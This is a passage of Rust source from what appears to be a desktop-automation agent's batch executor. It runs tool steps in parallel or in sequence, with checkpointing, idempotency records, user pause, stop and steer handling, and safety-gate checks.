            let _ = task_machine.transition(crate::pilot::task_state::TaskStatus::Stopped);
        } else if failed {
            let _ = task_machine.transition(crate::pilot::task_state::TaskStatus::Failed);
        } else {
            let any_mutated = task_machine.steps().iter().any(|s| s.requires_mutation && s.completed);
            if let crate::pilot::task_state::AssessorVerdict::Blocked(reason) =
                task_machine.assess_and_complete(if any_mutated { "changed" } else { "read" }, false, None)
            {
                eprintln!("[auto_dag] task_state assessor blocked completion: {reason}");
                lines.push(format!("[auto_dag] assessor blocked completion: {reason}"));
            }
        }
        if let Some(ref mut cp) = checkpoint {
            cp.completed_steps = completed;
            cp.updated_at = durable::now_iso();
            cp.status = if steer_interrupted {
                "steer_interrupted".into()
            } else if failed {
                "failed".into()
            } else {
                "completed".into()
            };
            if let Some(ref w) = cp_writer {
                w.enqueue(cp.clone());
            }
        }
    } else if parallel {
        // Concurrent execution with bounded concurrency (32), per-computer fairness, and remote sub-batch pushdown
        for (idx, step) in steps.iter().enumerate() {
            let tool = step
                .get("tool")
                .and_then(|v| v.as_str())
                .ok_or_else(|| format!("Step {} missing 'tool'", idx + 1))?;
            if tool == "Batch" {
                return Err("Nested Batch calls are not allowed".into());
            }
        }
        let plan = BatchDagPlan::build_independent(steps);
        let mut sched = FairDagScheduler::new(plan, BATCH_MAX_CONCURRENCY);
        let mut join_set: tokio::task::JoinSet<Vec<BatchStepOutcome>> = tokio::task::JoinSet::new();

        // Remote Sub-Batch Pushdown: coalesce >= 2 parallel steps targeting the same remote spoke
        if !subbatch_json {
            if let Some(hub) = crate::client::reach(st) {
                let ready_unlocked = sched.ready_unlocked_indices();
                let mut candidates: Vec<PushdownCandidate> = Vec::new();
                let mut node_map: HashMap<String, crate::hub::Node> = HashMap::new();
                let mut meta_map: HashMap<usize, SubBatchStepMeta> = HashMap::new();

                for idx in ready_unlocked {
                    let step = &steps[idx];
                    let Some(comp) = step_target_computer(step) else {
                        continue;
                    };
                    let Ok(crate::hub::Target::Remote(node)) = hub.resolve(Some(comp)) else {
                        continue;
                    };
                    let tool = step.get("tool").and_then(|v| v.as_str()).unwrap_or("").to_string();
                    let idem_key = step
                        .get("idempotency_key")
                        .and_then(|v| v.as_str())
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(str::to_string);

                    if resume {
                        if let Some(ref cp) = checkpoint {
                            if let Some(prev) = cp.steps.get(&idx) {
                                if prev.status == "ok" {
                                    completed += 1;
                                    skipped_resume += 1;
                                    lines[idx] = format!(
                                        "[{}] SKIP-RESUME {tool} (already ok at {}): {}",
                                        idx + 1,
                                        prev.completed_at,
                                        prev.summary
                                    );
                                    sched.pop_for_pushdown(&[idx]);
                                    sched.mark_completed(idx);
                                    continue;
                                }
                            }
                        }
                    }
                    if let Some(ref ik) = idem_key {
                        let ef = infer_step_expect_file(step, &tool, None);
                        match durable::evaluate_and_reconcile_idempotency(
                            &st.cfg.dir,
                            ik,
                            ef.as_deref(),
                        ) {
                            IdempotencyDecision::Proceed => {}
                            IdempotencyDecision::SkipCompleted(prev)
                            | IdempotencyDecision::SkipReconciled(prev)
                            | IdempotencyDecision::SkipInFlightUnreconciled(prev) => {
                                completed += 1;
                                skipped_idem += 1;
                                lines[idx] = format!(
                                    "[{}] SKIP-IDEMPOTENT {tool} (key={ik}, done {}): {}",
                                    idx + 1,
                                    prev.completed_at,
                                    prev.summary
                                );
                                sched.pop_for_pushdown(&[idx]);
                                sched.mark_completed(idx);
                                continue;
                            }
                        }
                    }

                    let raw_args = step.get("args").cloned().unwrap_or_else(|| json!({}));
                    let step_args = prepare_step_args(raw_args, &profile_map, &vars);
                    if !is_step_pushdown_eligible(step, &tool, &step_args, batch_auto_heal) {
                        continue;
                    }
                    let substep = build_remote_substep(step, &tool, step_args.clone());
                    let node_name = node.name.clone();
                    node_map.entry(node_name.clone()).or_insert(node);
                    meta_map.insert(
                        idx,
                        SubBatchStepMeta {
                            orig_idx: idx,
                            tool,
                            save_as: None,
                            idem_key,
                            step_args,
                            step_raw: step.clone(),
                        },
                    );
                    candidates.push(PushdownCandidate {
                        orig_idx: idx,
                        node_name,
                        substep,
                    });
                }

                let (groups, _singles) = coalesce_remote_candidates(candidates, |name| {
                    node_map
                        .get(name)
                        .map(|n| crate::hub::subbatch_max_steps(&n.version))
                        .unwrap_or(BATCH_MAX_STEPS)
                });
                for group in groups {
                    let Some(node) = node_map.get(&group.node_name).cloned() else {
                        continue;
                    };
                    sched.pop_for_pushdown(&group.orig_indices);
                    let mut metas = Vec::with_capacity(group.orig_indices.len());
                    for &oi in &group.orig_indices {
                        if let Some(m) = meta_map.remove(&oi) {
                            metas.push(m);
                        }
                    }
                    if metas.len() != group.substeps.len() {
                        continue;
                    }
                    subbatches_pushed += 1;
                    subbatch_steps_pushed += metas.len();
                    let st_c = st.clone();
                    let hub_c = hub.clone();
                    let tid_c = task_id.clone();
                    let substeps = group.substeps;
                    crate::client::spawn(&mut join_set,async move {
                        execute_remote_subbatch_group(
                            st_c,
                            hub_c,
                            node,
                            metas,
                            substeps,
                            0,
                            max_chars,
                            batch_auto_heal,
                            tid_c,
                        )
                        .await
                    });
                }
            }
        }

        let mut steer_interrupted = false;
        let total_steps = steps.len();
        while sched.remaining() > 0 {
            let steer_seen_gen = st.control.current_steer_gen();
            if !subbatch_json {
                let pending_steers = st.control.drain_steer();
                if !pending_steers.is_empty() {
                    let summary = drain_dag_on_steer(
                        &st.control,
                        &pending_steers,
                        &mut join_set,
                        &mut sched,
                        &mut lines,
                        &mut completed,
                        total_steps,
                        false,
                        &mut checkpoint,
                        &cp_writer,
                    )
                    .await;
                    lines.push(summary);
                    steer_interrupted = true;
                    break;
                }
            }
            if let Err(abort_msg) = crate::interrupt::check_interrupt() {
                join_set.abort_all();
                failed = true;
                lines.push(format!("[parallel] ABORTED: {abort_msg}"));
                break;
            }
            while let Some(idx) = sched.pop_next_runnable() {
                let step = &steps[idx];
                let tool = step
                    .get("tool")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .to_string();
                let idem_key = step
                    .get("idempotency_key")
                    .and_then(|v| v.as_str())
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .map(str::to_string);

                // Resume skip check
                if resume {
                    if let Some(ref cp) = checkpoint {
                        if let Some(prev) = cp.steps.get(&idx) {
                            if prev.status == "ok" {
                                completed += 1;
                                skipped_resume += 1;
                                lines[idx] = format!(
                                    "[{}] SKIP-RESUME {tool} (already ok at {}): {}",
                                    idx + 1,
                                    prev.completed_at,
                                    prev.summary
                                );
                                sched.mark_completed(idx);
                                continue;
                            }
                        }
                    }
                }
                // Idempotency skip check (Two-Phase WAL crash reconciliation)
                let step_ef = infer_step_expect_file(step, &tool, None);
                if let Some(ref ik) = idem_key {
                    match durable::evaluate_and_reconcile_idempotency(
                        &st.cfg.dir,
                        ik,
                        step_ef.as_deref(),
                    ) {
                        IdempotencyDecision::Proceed => {}
                        IdempotencyDecision::SkipCompleted(prev)
                        | IdempotencyDecision::SkipReconciled(prev)
                        | IdempotencyDecision::SkipInFlightUnreconciled(prev) => {
                            completed += 1;
                            skipped_idem += 1;
                            lines[idx] = format!(
                                "[{}] SKIP-IDEMPOTENT {tool} (key={ik}, done {}): {}",
                                idx + 1,
                                prev.completed_at,
                                prev.summary
                            );
                            sched.mark_completed(idx);
                            continue;
                        }
                    }
                }

                let st_c = st.clone();
                let step_c = step.clone();
                let tid_c = task_id.clone();
                let prof_c = profile_map.clone();
                let vars_c = vars.clone();
                crate::client::spawn(&mut join_set,async move {
                    let raw_args = step_c.get("args").cloned().unwrap_or_else(|| json!({}));
                    let step_args = prepare_step_args(raw_args, &prof_c, &vars_c);
                    let step_ef_resolved =
                        infer_step_expect_file(&step_c, &tool, Some(&step_args)).or(step_ef);
                    if let Some(ref ik) = idem_key {
                        let _ = durable::begin_idempotency_intent_async(
                            st_c.cfg.dir.clone(),
                            ik.clone(),
                            tid_c.clone(),
                            tool.clone(),
                            step_ef_resolved.clone(),
                        )
                        .await;
                    }
                    let (dt, attempts, step_err, mut preview, raw_text) = execute_step_with_retries(&st_c, &tool, step_args, &step_c, max_chars, batch_auto_heal).await;
                    if attempts > 1 && step_err.is_none() {
                        preview = format!("{preview} [recovered after {} retries]", attempts - 1);
                    }
                    if step_err.is_none() {
                        if let Some(ref ik) = idem_key {
                            let _ = durable::record_idempotency_async(
                                st_c.cfg.dir.clone(),
                                ik.clone(),
                                tid_c,
                                tool.clone(),
                                preview.clone(),
                            )
                            .await;
                        }
                    } else if let Some(ref ik) = idem_key {
                        let _ = durable::clear_idempotency_if_inflight_async(
                            st_c.cfg.dir.clone(),
                            ik.clone(),
                            step_ef_resolved,
                        )
                        .await;
                    }
                    vec![BatchStepOutcome {
                        idx,
                        wtag: 0,
                        tool,
                        save_as: None,
                        idem_key,
                        ms: dt,
                        attempts,
                        step_err,
                        preview,
                        raw_text,
                    }]
                });
            }

            if join_set.is_empty() {
                break;
            }
            let joined_opt = tokio::select! {
                biased;
                abort_msg = crate::interrupt::global().cancelled() => {
                    join_set.abort_all();
                    failed = true;
                    lines.push(format!("[parallel] ABORTED: {abort_msg}"));
                    break;
                }
                _ = st.control.wait_for_steer_since(steer_seen_gen), if !subbatch_json => {
                    let pending_steers = st.control.drain_steer();
                    if !pending_steers.is_empty() {
                        let summary = drain_dag_on_steer(
                            &st.control,
                            &pending_steers,
                            &mut join_set,
                            &mut sched,
                            &mut lines,
                            &mut completed,
                            total_steps,
                            false,
                            &mut checkpoint,
                            &cp_writer,
                        )
                        .await;
                        lines.push(summary);
                        steer_interrupted = true;
                        break;
                    }
                    continue;
                }
                res = join_set.join_next() => res,
            };
            if let Some(joined) = joined_opt {
                match joined {
                    Ok(outcomes) => {
                        for out in outcomes {
                            let BatchStepOutcome {
                                idx,
                                wtag: _,
                                tool,
                                save_as: _,
                                idem_key,
                                ms: dt,
                                attempts,
                                step_err,
                                preview,
                                raw_text,
                            } = out;
                            sched.mark_completed(idx);
                            step_times.push(dt);
                            if subbatch_json {
                                subbatch_results[idx] = Some(SubBatchStepResult {
                                    index: idx,
                                    ok: step_err.is_none(),
                                    ms: dt,
                                    attempts,
                                    err: step_err.clone(),
                                    preview: preview.clone(),
                                    raw: raw_text,
                                });
                            }
                            if let Some(err) = step_err {
                                failed = true;
                                lines[idx] = format!("[{}] FAIL {tool} ({dt}ms): {err}", idx + 1);
                                if let Some(ref mut cp) = checkpoint {
                                    cp.steps.insert(
                                        idx,
                                        StepCheckpoint {
                                            index: idx,
                                            tool,
                                            idempotency_key: idem_key,
                                            status: "fail".into(),
                                            duration_ms: dt,
                                            completed_at: durable::now_iso(),
                                            summary: crate::util::truncate_chars(&err, 180),
                                        },
                                    );
                                    cp.completed_steps = completed;
                                    cp.updated_at = durable::now_iso();
                                    if let Some(ref w) = cp_writer {
                                        w.enqueue(cp.clone());
                                    }
                                }
                            } else {
                                completed += 1;
                                lines[idx] = format!("[{}] OK   {tool} ({dt}ms): {preview}", idx + 1);
                                if let Some(ref mut cp) = checkpoint {
                                    cp.steps.insert(
                                        idx,
                                        StepCheckpoint {
                                            index: idx,
                                            tool,
                                            idempotency_key: idem_key,
                                            status: "ok".into(),
                                            duration_ms: dt,
                                            completed_at: durable::now_iso(),
                                            summary: preview,
                                        },
                                    );
                                    cp.completed_steps = completed;
                                    cp.updated_at = durable::now_iso();
                                    if let Some(ref w) = cp_writer {
                                        w.enqueue(cp.clone());
                                    }
                                }
                            }
                        }
                    }
                    Err(e) => {
                        failed = true;
                        lines.push(format!("[?] FAIL join error: {e}"));
                    }
                }
            }
        }
        if let Some(ref mut cp) = checkpoint {
            cp.completed_steps = completed;
            cp.updated_at = durable::now_iso();
            cp.status = if steer_interrupted {
                "steer_interrupted".into()
            } else if failed {
                "failed".into()
            } else {
                "completed".into()
            };
            if let Some(ref w) = cp_writer {
                w.enqueue(cp.clone());
            }
        }
    } else {
        // Sequential execution with non-blocking coalesced atomic checkpointing
        // `[W31-03]` Supports `stream_queue: true` to drain live appended steps from `AgentControl`.
        lines.clear();
        let mut dyn_steps: Vec<Value> = steps.to_vec();
        if stream_queue {
            while dyn_steps.len() < BATCH_MAX_STEPS {
                if let Some(qstep) = pop_safe_live_step(&st.control) {
                    dyn_steps.push(qstep);
                } else {
                    break;
                }
            }
        }
        let mut steer_interrupted = false;
        let mut last_badge_at: Option<Instant> = None;
        let mut idx: usize = 0;
        while idx < dyn_steps.len() {
            let total_steps = dyn_steps.len();
            let step = &dyn_steps[idx];
            // [W14-03] Mid-Batch live [STEER_INTERRUPT] preemption: poll pending user voice/text
            // steers between every step so workflows pivot immediately without triggering AbortFlag.
            if !subbatch_json {
                let pending_steers = st.control.drain_steer();
                if !pending_steers.is_empty() {
                    let combined = pending_steers
                        .iter()
                        .map(|d| d.text.as_str())
                        .collect::<Vec<_>>()
                        .join("; ");
                    let vseq = crate::vision_ring::global_ring()
                        .latest_meta()
                        .map(|m| m.seq)
                        .unwrap_or(0);
                    lines.push(format!(
                        "[STEER_INTERRUPT: \"{combined}\"] (halted cleanly before step {}/{total_steps}, vision_seq={vseq})",
                        idx + 1
                    ));
                    steer_interrupted = true;
                    if let Some(ref mut cp) = checkpoint {
                        cp.completed_steps = completed;
                        cp.status = "steer_interrupted".into();
                        cp.updated_at = durable::now_iso();
                        if let Some(ref w) = cp_writer {
                            w.enqueue(cp.clone());
                        }
                    }
                    break;
                }
            }
            // `[W23-01]` Opt-in zero-click human takeover quiescence auto-resume in Batch
            if !subbatch_json
                && st.control.takeover_auto_resume_ms() > 0
                && !st.control.is_manual_pause()
                && !crate::interrupt::global().is_aborted()
                && crate::interrupt::global().takeover_state()
                    == crate::interrupt::TakeoverState::UserTakeover
            {
                let q_ms = st.control.takeover_auto_resume_ms();
                let prev_app = current_frontmost_app_opt();
                match await_human_takeover_quiescence(
                    crate::vision_ring::global_ring(),
                    crate::interrupt::global(),
                    &st.control,
                    q_ms,
                    60_000,
                    prev_app,
                    current_frontmost_app_opt,
                )
                .await
                {
                    Ok(delta) => {
                        let _ = st.control.auto_resume_from_takeover();
                        lines.push(format!("[{}] RESUMED {}", idx + 1, delta.format_compact()));
                    }
                    Err(e) => {
                        lines.push(format!("[{}] TAKEOVER-HALT: {e}", idx + 1));
                        failed = true;
                        if let Some(ref mut cp) = checkpoint {
                            cp.status = "aborted_by_user".into();
                            cp.updated_at = durable::now_iso();
                            if let Some(ref w) = cp_writer {
                                w.enqueue(cp.clone());
                            }
                        }
                        break;
                    }
                }
            }
            if let Err(abort_msg) = crate::interrupt::check_interrupt() {
                lines.push(format!("[{}] ABORTED: {abort_msg}", idx + 1));
                failed = true;
                if let Some(ref mut cp) = checkpoint {
                    cp.status = "aborted_by_user".into();
                    cp.updated_at = durable::now_iso();
                    if let Some(ref w) = cp_writer {
                        w.enqueue(cp.clone());
                    }
                }
                break;
            }
            if !subbatch_json {
                let should_emit_badge = idx == 0
                    || idx + 1 == total_steps
                    || last_badge_at
                        .map(|t| t.elapsed() >= Duration::from_millis(100))
                        .unwrap_or(true);
                if should_emit_badge {
                    let step_tool = step.get("tool").and_then(|v| v.as_str()).unwrap_or("Step");
                    st.overlay.notify_status_badge(
                        crate::overlay::ActionKind::Scan,
                        format!("Batch {}/{total_steps}: {step_tool}", idx + 1),
                        format!("Executing {step_tool}"),
                        format!("STEP {}/{total_steps}", idx + 1),
                    );
                    last_badge_at = Some(Instant::now());
                }
            }
            match st.control.state() {
                crate::control::RunState::Paused => {
                    lines.push(format!("[{}] STOPPED: paused by user before step", idx + 1));
                    failed = true;
                    if let Some(ref mut cp) = checkpoint {
                        cp.status = "stopped".into();
                        cp.updated_at = durable::now_iso();
                        if let Some(ref w) = cp_writer {
                            w.enqueue(cp.clone());
                        }
                    }
                    break;
                }
                crate::control::RunState::Stopped => {
                    lines.push(format!("[{}] STOPPED: stopped by user before step", idx + 1));
                    failed = true;
                    if let Some(ref mut cp) = checkpoint {
                        cp.status = "stopped".into();
                        cp.updated_at = durable::now_iso();
                        if let Some(ref w) = cp_writer {
                            w.enqueue(cp.clone());
                        }
                    }
                    break;
                }
                crate::control::RunState::Running => {}
            }

            let tool = step
                .get("tool")
                .and_then(|v| v.as_str())
                .ok_or_else(|| format!("Step {} missing 'tool'", idx + 1))?;
            if tool == "Batch" {
                return Err("Nested Batch calls are not allowed".into());
            }
            let idem_key = step
                .get("idempotency_key")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string);

            // Re-read data for bound steps. A saved preview is not a complete JSON result.
            if resume && !(bound_steps.is_some() && step["save_as"].is_string()) {
                if let Some(ref cp) = checkpoint {
                    if let Some(prev) = cp.steps.get(&idx) {
                        if prev.status == "ok" {
                            completed += 1;
                            skipped_resume += 1;
                            lines.push(format!(
                                "[{}] SKIP-RESUME {tool} (already ok at {}): {}",
                                idx + 1,
                                prev.completed_at,
                                prev.summary
                            ));
                            idx += 1;
                            continue;
                        }
                    }
                }
            }

            // Idempotency skip check (Two-Phase WAL crash reconciliation: prevents double-submit
            // even across mid-step OS SIGKILL crashes)
            let step_ef = infer_step_expect_file(step, tool, None);
            if let Some(ref ik) = idem_key {
                let decision = durable::evaluate_and_reconcile_idempotency(
                    &st.cfg.dir,
                    ik,
                    step_ef.as_deref(),
                );
                let skip_info = match decision {
                    IdempotencyDecision::Proceed => None,
                    IdempotencyDecision::SkipCompleted(prev) => Some(("SKIP-IDEMPOTENT", prev)),
                    IdempotencyDecision::SkipReconciled(prev) => {
                        Some(("SKIP-IDEMPOTENT-RECONCILED", prev))
                    }
                    IdempotencyDecision::SkipInFlightUnreconciled(prev) => {
                        Some(("SKIP-IDEMPOTENT-INFLIGHT", prev))
                    }
                };
                if let Some((tag, prev)) = skip_info {
                    completed += 1;
                    skipped_idem += 1;
                    lines.push(format!(
                        "[{}] {tag} {tool} (key={ik}, done {}): {}",
                        idx + 1,
                        prev.completed_at,
                        prev.summary
                    ));
                    if let Some(ref mut cp) = checkpoint {
                        cp.steps.insert(
                            idx,
                            StepCheckpoint {
                                index: idx,
                                tool: tool.to_string(),
                                idempotency_key: Some(ik.clone()),
                                status: "ok".into(),
                                duration_ms: 0,
                                completed_at: prev.completed_at,
                                summary: format!("idempotent-skip: {}", prev.summary),
                            },
                        );
                        cp.completed_steps = completed;
                        cp.updated_at = durable::now_iso();
                        if let Some(ref w) = cp_writer {
                            w.enqueue(cp.clone());
                            w.flush_now();
                        }
                    }
                    idx += 1;
                    continue;
                }
            }

            // Conditional branching inside Batch (local ~50ms decisions without waking cloud LLM)
            if let Some(skip_reason) = check_step_condition(step, &last_output, &vars) {
                if let Some(else_s) = step.get("else_step").and_then(|v| v.as_object()) {
                    let e_tool = else_s.get("tool").and_then(|v| v.as_str()).unwrap_or("");
                    let e_args_raw = else_s.get("args").cloned().unwrap_or_else(|| json!({}));
                    let e_args = prepare_step_args(e_args_raw, &profile_map, &vars);
                    if !e_tool.is_empty() && e_tool != "Batch" {
                        let (edt, _, eerr, eprev, eraw) = execute_step_with_retries(st, e_tool, e_args, &json!({}), max_chars, false).await;
                        if eerr.is_none() {
                            completed += 1;
                            last_output = eraw;
                            lines.push(format!("[{}] ELSE-OK {e_tool} ({edt}ms, {skip_reason}): {eprev}", idx + 1));
                            idx += 1;
                            continue;
                        } else {
                            lines.push(format!("[{}] ELSE-FAIL {e_tool} ({edt}ms): {}", idx + 1, eerr.unwrap_or_default()));
                            failed = true;
                            if default_on_error != "continue" { break; }
                            idx += 1;
                            continue;
                        }
                    }
                }
                completed += 1;
                lines.push(format!("[{}] SKIP-COND {tool} ({skip_reason})", idx + 1));
                idx += 1;
                continue;
            }

            let raw_args = step.get("args").cloned().unwrap_or_else(|| json!({}));
            let mut step_args = prepare_step_args(raw_args, &profile_map, &vars);
            crate::pilot::from_json::resolve(steps, step, &mut step_args, &vars)
                .map_err(|e| format!("Step {} not run. {e}. Check earlier effects before retrying", idx+1))?;
            if let Some((pf_idx, pf_ref, pf_rect, pf_seq, pf_lgen)) = prefetched_next.take() {
                if pf_idx == idx {
                    let step_tref = step
                        .get("target_ref")
                        .or_else(|| step_args.get("target_ref"))
                        .and_then(|v| v.as_str())
                        .map(str::trim);
                    let cur_lgen = labels_generation_fingerprint(&st);
                    if step_tref == Some(pf_ref.as_str())
                        && is_prefetched_target_valid(
                            crate::vision_ring::global_ring(),
                            pf_seq,
                            pf_rect,
                            pf_lgen,
                            cur_lgen,
                        )
                    {
                        speculative_prefetch_hits += 1;
                        crate::vision_ring::global_efficiency().record_prefetch_hit();
                        if matches!(tool, "Click" | "Move" | "Hover" | "DoubleClick" | "RightClick")
                            && step_args.get("loc").is_none()
                        {
                            if let Some(obj) = step_args.as_object_mut() {
                                let cx = pf_rect[0] + pf_rect[2] / 2;
                                let cy = pf_rect[1] + pf_rect[3] / 2;
                                obj.insert("loc".into(), json!([cx, cy]));
                            }
                        }
                    }
                }
            }
            let on_err = step
                .get("on_error")
                .and_then(|v| v.as_str())
                .unwrap_or(default_on_error);
            let step_auto_heal = step.get("auto_heal").and_then(|v| v.as_bool()).unwrap_or(batch_auto_heal);
            let step_ef_resolved =
                infer_step_expect_file(step, tool, Some(&step_args)).or(step_ef);

            // Live Zero-Gap 3-Lane HCU classification + guard_target intent check + focus-hijack fence.
            let step_user_intent = step
                .get("user_intent")
                .or_else(|| a.get("user_intent"))
                .and_then(|v| v.as_str());
            let step_expected_app = step
                .get("expected_app")
                .or_else(|| a.get("expected_app"))
                .and_then(|v| v.as_str());
            let step_is_bg = step_args
                .get("background")
                .and_then(|v| v.as_bool())
                .unwrap_or(false)
                || step_args.get("window_handle").is_some();
            let live_front_for_fence = if step_expected_app.is_some() && !step_is_bg {
                current_frontmost_app_uncached_opt()
            } else {
                None
            };
            if let Err(fence_err) = crate::pilot::zero_gap::pre_step_batch_gate(
                tool,
                &step_args,
                step_user_intent,
                step_expected_app,
                live_front_for_fence.as_deref(),
                step_is_bg,
            ) {
                if live_chunk_plan.is_some() {
                    crate::pilot::zero_gap::global_metrics()
                        .rtc_stale_drops
                        .fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                    if let Ok(mut tree) = crate::pilot::speculative_probe::global_speculative_probe().lock() {
                        let _ = tree.pivot_and_discard_all();
                    }
                    lines.push(format!("[{}] FAIL {tool} (0ms): [ZERO-GAP CHUNK ABORT] {fence_err}", idx + 1));
                } else {
                    lines.push(format!("[{}] FAIL {tool} (0ms): {fence_err}", idx + 1));
                }
                failed = true;
                if on_err == "stop" {
                    break;
                }
                idx += 1;
                continue;
            }

            // Persist write-ahead `in_flight` idempotency intent with fsync BEFORE executing
            // any side effect so an ungraceful OS SIGKILL mid-step can NEVER cause duplicates.
            if let Some(ref ik) = idem_key {
                let _ = durable::begin_idempotency_intent_async(
                    st.cfg.dir.clone(),
                    ik.clone(),
                    task_id.clone(),
                    tool.to_string(),
                    step_ef_resolved.clone(),
                )
                .await;
            }

            let (dt, attempts, step_err, mut preview, raw_text) = tokio::select! {
                biased;
                abort_msg = crate::interrupt::global().cancelled() => {
                    lines.push(format!("[{}] ABORTED: {abort_msg}", idx + 1));
                    failed = true;
                    if let Some(ref mut cp) = checkpoint {
                        cp.status = "aborted_by_user".into();
                        cp.updated_at = durable::now_iso();
                        if let Some(ref w) = cp_writer {
                            w.enqueue(cp.clone());
                        }
                    }
                    break;
                }
                res = execute_step_with_retries(
                    st,
                    tool,
                    step_args,
                    step,
                    if idx + 1 == total_steps && matches!(tool, "Snapshot" | "Screenshot") { 65_536 } else { max_chars },
                    step_auto_heal,
                ) => res,
            };

            step_times.push(dt);
            if attempts > 1 && step_err.is_none() {
                preview = format!("{preview} [recovered after {} retries]", attempts - 1);
            }

            // A press can have nothing to do, like Clear on an empty sum. The presses
            // after it still mean what they meant if all were aimed at this screen.
            let quiet = !quiet_before
                && !ordered
                && a.get("on_error").is_none()
                && ["on_error", "verify_contains", "verify_not_contains"].iter().all(|k| step.get(*k).is_none())
                && step_err.as_deref().is_some_and(|err| {
                    let points = listed_points(st);
                    quiet_press(&steps[idx..], err, |args| listed(&points, args))
                });
            quiet_before = quiet;
            if quiet {
                lines.push(format!("[{}] QUIET {tool} ({dt}ms): sent, nothing changed. Went on: every later press was already on screen.", idx + 1));
                if let Some(ref mut cp) = checkpoint {
                    cp.steps.insert(
                        idx,
                        StepCheckpoint {
                            index: idx,
                            tool: tool.to_string(),
                            idempotency_key: idem_key,
                            // Sent, so a resumed batch must not send it again.
                            status: "ok".into(),
                            duration_ms: dt,
                            completed_at: durable::now_iso(),
                            summary: "sent, nothing changed".into(),
                        },
                    );
                }
            } else if let Some(err) = step_err {
                if let Some(ref ik) = idem_key {
                    let _ = durable::clear_idempotency_if_inflight_async(
                        st.cfg.dir.clone(),
                        ik.clone(),
                        step_ef_resolved.clone(),
                    )
                    .await;
                }
                lines.push(format!("[{}] FAIL {tool} ({dt}ms): {err}", idx + 1));
                if batch_narrate {
                    let target_lbl = step
                        .get("args")
                        .and_then(|ag| {
                            ag.get("label")
                                .or_else(|| ag.get("target_ref"))
                                .or_else(|| ag.get("name"))
                                .or_else(|| ag.get("shortcut"))
                                .or_else(|| ag.get("url"))
                        })
                        .and_then(|v| v.as_str());
                    let outcome_tag = if err.contains("[GUARDRAIL") || err.contains("[SAFETY GATE") {
                        "blocked"
                    } else {
                        "error"
                    };
                    let caption = format_step_narration(idx + 1, total_steps, tool, target_lbl, outcome_tag, dt);
                    emit_step_narration(st, &caption);
                }
                failed = true;
                if let Some(ref mut cp) = checkpoint {
                    cp.steps.insert(
                        idx,
                        StepCheckpoint {
                            index: idx,
                            tool: tool.to_string(),
                            idempotency_key: idem_key,
                            status: "fail".into(),
                            duration_ms: dt,
                            completed_at: durable::now_iso(),
                            summary: crate::util::truncate_chars(&err, 180),
                        },
                    );
                    cp.completed_steps = completed;
                    cp.updated_at = durable::now_iso();
                    cp.status = "failed".into();
                    if let Some(ref w) = cp_writer {
                        w.enqueue(cp.clone());
                    }
                }
                if on_err != "continue" {
                    break;
                }
            } else {
                completed += 1;
                last_output = raw_text.clone();
                if let Some(var_name) = step.get("save_as").and_then(|v| v.as_str()).filter(|s| !s.is_empty()) {
                    vars.insert(var_name.to_string(), clean_var_value(&raw_text));
                }
                lines.push(format!("[{}] OK   {tool} ({dt}ms): {preview}", idx + 1));
                if batch_narrate {
                    let target_lbl = step
                        .get("args")
                        .and_then(|ag| {
                            ag.get("label")
                                .or_else(|| ag.get("target_ref"))
                                .or_else(|| ag.get("name"))
                                .or_else(|| ag.get("shortcut"))
                                .or_else(|| ag.get("url"))
                        })
                        .and_then(|v| v.as_str());
                    let caption = format_step_narration(idx + 1, total_steps, tool, target_lbl, "settled", dt);
                    emit_step_narration(st, &caption);
                }
                let had_idem = idem_key.is_some();
                if let Some(ref ik) = idem_key {
                    let _ = durable::record_idempotency_async(
                        st.cfg.dir.clone(),
                        ik.clone(),
                        task_id.clone(),
                        tool.to_string(),
                        preview.clone(),
                    )
                    .await;
                }
                if let Some(ref mut cp) = checkpoint {
                    cp.steps.insert(
                        idx,
                        StepCheckpoint {
                            index: idx,
                            tool: tool.to_string(),
                            idempotency_key: idem_key,
                            status: "ok".into(),
                            duration_ms: dt,
                            completed_at: durable::now_iso(),
                            summary: preview,
                        },
                    );
                    cp.completed_steps = completed;
                    cp.updated_at = durable::now_iso();
                    if let Some(ref w) = cp_writer {
                        w.enqueue(cp.clone());
                        if had_idem {
                            w.flush_now();
                        }
                    }
                }
            }

            let has_visual_stable = step
                .get("until_visual_stable_ms")
                .and_then(|v| v.as_u64())
                .is_some_and(|ms| ms > 0);
            if let Some(w_ms) = step.get("wait_ms").and_then(|v| v.as_u64()).filter(|&w| w > 0) {
                let w_clamped = w_ms.min(10000);
                let tail_ms = if prefetch_next_target && !has_visual_stable && idx + 1 < dyn_steps.len() {
                    w_clamped.min(150)
                } else {
                    0
                };
                let lead_ms = w_clamped.saturating_sub(tail_ms);
                let mut steered_during_wait = false;
                if lead_ms > 0 {
                    if !subbatch_json {
                        let seen_gen = st.control.current_steer_gen();
                        if st.control.pending_steer_count() == 0 {
                            tokio::select! {
                                _ = tokio::time::sleep(Duration::from_millis(lead_ms)) => {}
                                _ = st.control.wait_for_steer_since(seen_gen) => { steered_during_wait = true; }
                            }
                        } else {
                            steered_during_wait = true;
                        }
                    } else {
                        tokio::time::sleep(Duration::from_millis(lead_ms)).await;
                    }
                }
                if tail_ms > 0 && !steered_during_wait {
                    let next_step = &steps[idx + 1];
                    let tail_pf = next_step
                        .get("target_ref")
                        .or_else(|| next_step.get("args").and_then(|a| a.get("target_ref")))
                        .and_then(|v| v.as_str())
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(|tref| {
                            let st_pf = st.clone();
                            let tref_s = tref.to_string();
                            let next_idx = idx + 1;
                            tokio::task::spawn_blocking(move || {
                                if crate::privacy::global().check_frontmost_sensitive().is_some() {
                                    return None;
                                }
                                let lgen = labels_generation_fingerprint(&st_pf);
                                let rect = resolve_target_ref_rect(&st_pf, &tref_s)?;
                                let seq = crate::vision_ring::global_ring()
                                    .latest_meta()
                                    .map(|m| m.seq)
                                    .unwrap_or(0);
                                Some((next_idx, tref_s, rect, seq, lgen))
                            })
                        });
                    if !subbatch_json {
                        let seen_gen = st.control.current_steer_gen();
                        if st.control.pending_steer_count() == 0 {
                            tokio::select! {
                                _ = tokio::time::sleep(Duration::from_millis(tail_ms)) => {}
                                _ = st.control.wait_for_steer_since(seen_gen) => { steered_during_wait = true; }
                            }
                        } else {
                            steered_during_wait = true;
                        }
                    } else {
                        tokio::time::sleep(Duration::from_millis(tail_ms)).await;
                    }
                    if !steered_during_wait && !crate::interrupt::global().is_aborted() {
